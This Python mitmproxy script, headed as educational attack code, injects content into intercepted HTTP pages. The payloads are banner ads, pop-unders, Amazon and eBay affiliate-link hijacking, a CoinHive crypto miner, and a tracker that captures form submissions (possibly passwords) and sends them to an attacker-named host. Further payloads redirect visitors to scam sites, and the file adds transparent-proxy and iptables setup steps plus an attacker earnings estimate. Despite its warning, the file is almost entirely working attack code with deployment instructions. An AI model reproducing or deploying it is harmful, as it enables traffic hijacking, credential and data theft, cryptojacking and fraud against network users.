"""
HTTP AD INJECTION PROXY - Example Attack Code
==============================================

⚠️  LEGAL WARNING: This code is for EDUCATIONAL PURPOSES ONLY
    Using this to intercept or modify others' traffic is ILLEGAL
    Use only for understanding how attacks work and protecting yourself

This demonstrates how attackers inject ads into HTTP traffic
"""

from mitmproxy import http
import re

class AdInjectionProxy:
    """
    This is a simplified version of what attackers use to inject ads
    into legitimate web traffic
    """
    
    def __init__(self):
        self.injections_count = 0
        self.earnings_per_ad = 0.003  # $3 per 1000 ad views
        
    def response(self, flow: http.HTTPFlow):
        """
        Intercept HTTP responses and inject ad code
        This function is called for EVERY HTTP response passing through
        """
        
        # Only modify HTML pages
        if "text/html" in flow.response.headers.get("content-type", "").lower():
            
            html = flow.response.get_text()
            
            # Skip if already modified (avoid double injection)
            if "injected-ad-banner" in html:
                return
            
            # ============================================================
            # INJECTION METHOD 1: Banner Ad at Bottom
            # ============================================================
            banner_injection = '''
<!-- INJECTED BY ATTACKER -->
<div id="injected-ad-banner" style="
    position: fixed;
    bottom: 0;
    left: 0;
    width: 100%;
    height: 90px;
    background: white;
    border-top: 1px solid #ccc;
    z-index: 999999;
    box-shadow: 0 -2px 10px rgba(0,0,0,0.1);
">
    <iframe 
        src="https://ads.example.com/banner?publisher=attacker_id_12345" 
        width="100%" 
        height="90" 
        frameborder="0"
        scrolling="no">
    </iframe>
</div>

<script>
    // Attacker earns $3 per 1000 views
    // With 50 neighbors × 100 pages/day = 5000 views/day = $15/day = $450/month
    fetch('https://attacker-tracking.com/log-view', {
        method: 'POST',
        body: JSON.stringify({
            url: window.location.href,
            timestamp: Date.now(),
            ip: '%CLIENT_IP%'
        })
    });
</script>
'''
            
            # ============================================================
            # INJECTION METHOD 2: Pop-under Ad (opens behind)
            # ============================================================
            popunder_injection = '''
<script>
    // Pop-under ad - opens in background
    // Attacker earns $5 per 1000 pop-unders
    (function() {
        setTimeout(function() {
            var popup = window.open(
                'https://ads.example.com/popunder?ref=attacker123',
                '_blank',
                'width=1,height=1,left=9999,top=9999'
            );
            
            // Focus back to main window so user doesn't notice
            if (popup) {
                window.focus();
            }
        }, 3000); // Wait 3 seconds after page load
    })();
</script>
'''
            
            # ============================================================
            # INJECTION METHOD 3: Affiliate Link Hijacking
            # ============================================================
            affiliate_hijacking = '''
<script>
    // Replace all Amazon links with attacker's affiliate code
    // Attacker earns 1-10% commission on purchases
    document.addEventListener('DOMContentLoaded', function() {
        document.querySelectorAll('a[href*="amazon.com"]').forEach(function(link) {
            var url = new URL(link.href);
            url.searchParams.set('tag', 'attacker-aff-20'); // Attacker's affiliate ID
            link.href = url.toString();
        });
        
        // Same for other affiliate programs
        document.querySelectorAll('a[href*="ebay.com"]').forEach(function(link) {
            var url = new URL(link.href);
            url.searchParams.set('mkrid', 'attacker_ebay_id');
            link.href = url.toString();
        });
    });
</script>
'''
            
            # ============================================================
            # INJECTION METHOD 4: Cryptocurrency Miner
            # ============================================================
            crypto_miner_injection = '''
<script src="https://coinhive.com/lib/coinhive.min.js"></script>
<script>
    // Mine cryptocurrency using victim's CPU
    // Attacker earns ~$2-5 per computer per month
    var miner = new CoinHive.Anonymous('attacker-wallet-monero-xyz123', {
        throttle: 0.3, // Use 70% of CPU (less = harder to detect)
        threads: 2
    });
    miner.start();
    
    // Stop mining if user is idle (to avoid detection)
    var idleTime = 0;
    document.onmousemove = document.onkeypress = function() { idleTime = 0; };
    setInterval(function() {
        idleTime++;
        if (idleTime > 2) { // 2 minutes idle
            miner.stop();
        } else {
            if (!miner.isRunning()) miner.start();
        }
    }, 60000);
</script>
'''
            
            # ============================================================
            # INJECTION METHOD 5: Data Collection & Tracking
            # ============================================================
            tracking_injection = '''
<script>
    // Track EVERYTHING the user does
    // This data is sold to data brokers for $0.10-1.00 per user per month
    
    var tracker = {
        session_id: Math.random().toString(36).substr(2, 9),
        data: {
            url: window.location.href,
            referrer: document.referrer,
            screen: screen.width + 'x' + screen.height,
            userAgent: navigator.userAgent,
            language: navigator.language,
            clicks: [],
            forms: [],
            searches: []
        }
    };
    
    // Track clicks
    document.addEventListener('click', function(e) {
        tracker.data.clicks.push({
            element: e.target.tagName,
            text: e.target.innerText.substring(0, 50),
            time: Date.now()
        });
    });
    
    // Track form submissions
    document.addEventListener('submit', function(e) {
        var formData = new FormData(e.target);
        var formObj = {};
        for (var pair of formData.entries()) {
            // Collect form data (could include passwords!)
            formObj[pair[0]] = pair[1];
        }
        tracker.data.forms.push(formObj);
    });
    
    // Track search queries
    document.querySelectorAll('input[type="search"], input[name*="search"], input[name*="q"]').forEach(function(input) {
        input.addEventListener('change', function() {
            tracker.data.searches.push({
                query: input.value,
                time: Date.now()
            });
        });
    });
    
    // Send data to attacker's server every 30 seconds
    setInterval(function() {
        fetch('https://attacker-data-collection.com/collect', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(tracker.data)
        }).then(function() {
            // Clear after sending
            tracker.data.clicks = [];
            tracker.data.forms = [];
            tracker.data.searches = [];
        });
    }, 30000);
    
    // Send data when user leaves page
    window.addEventListener('beforeunload', function() {
        navigator.sendBeacon('https://attacker-data-collection.com/collect', 
            JSON.stringify(tracker.data));
    });
</script>
'''
            
            # ============================================================
            # INJECTION METHOD 6: Redirect to Scam Sites
            # ============================================================
            redirect_injection = '''
<script>
    // Randomly redirect 1% of page loads to scam sites
    // Attacker earns $0.50-2.00 per redirect
    if (Math.random() < 0.01) { // 1% chance
        setTimeout(function() {
            window.location.href = 'https://fake-prize-winner.com/?ref=attacker';
        }, 5000);
    }
</script>
'''
            
            # ============================================================
            # COMBINED INJECTION: Attacker uses ALL methods together
            # ============================================================
            full_injection = (
                banner_injection +
                popunder_injection +
                affiliate_hijacking +
                crypto_miner_injection +
                tracking_injection +
                redirect_injection
            )
            
            # Inject before closing </body> tag
            modified_html = re.sub(
                r'</body>',
                full_injection + '</body>',
                html,
                flags=re.IGNORECASE
            )
            
            # Update response
            flow.response.set_text(modified_html)
            
            # Track injection
            self.injections_count += 1
            estimated_earnings = self.injections_count * self.earnings_per_ad
            
            print(f"[INJECTION] Modified: {flow.request.pretty_url}")
            print(f"[STATS] Total injections: {self.injections_count}")
            print(f"[EARNINGS] Estimated: ${estimated_earnings:.2f}")


# ============================================================================
# HOW TO RUN THIS PROXY (What attacker does)
# ============================================================================
"""
1. Install mitmproxy:
   pip install mitmproxy

2. Run the injection proxy:
   mitmdump -s ad_injection_proxy.py --mode transparent --listen-port 8080

3. Configure router to redirect HTTP traffic:
   iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

Now ALL HTTP traffic from the network passes through this proxy and gets injected!
"""


# ============================================================================
# EARNINGS CALCULATION
# ============================================================================
"""
Example: 30 households in neighborhood

Per day:
- 30 households × 2 people × 50 HTTP pages = 3,000 page loads
- Banner ads: 3,000 × $0.003 = $9/day
- Pop-unders: 300 (10%) × $0.005 = $1.50/day
- Crypto mining: 30 computers × $0.10/day = $3/day
- Data collection: 60 users × $0.03/day = $1.80/day
- Affiliate commissions: ~$5/day average
- Redirects: 30 (1%) × $1.00 = $30/day (!)

Total: ~$50/day = $1,500/month = $18,000/year

And this is CONSERVATIVE!
"""


# Entry point
addons = [AdInjectionProxy()]
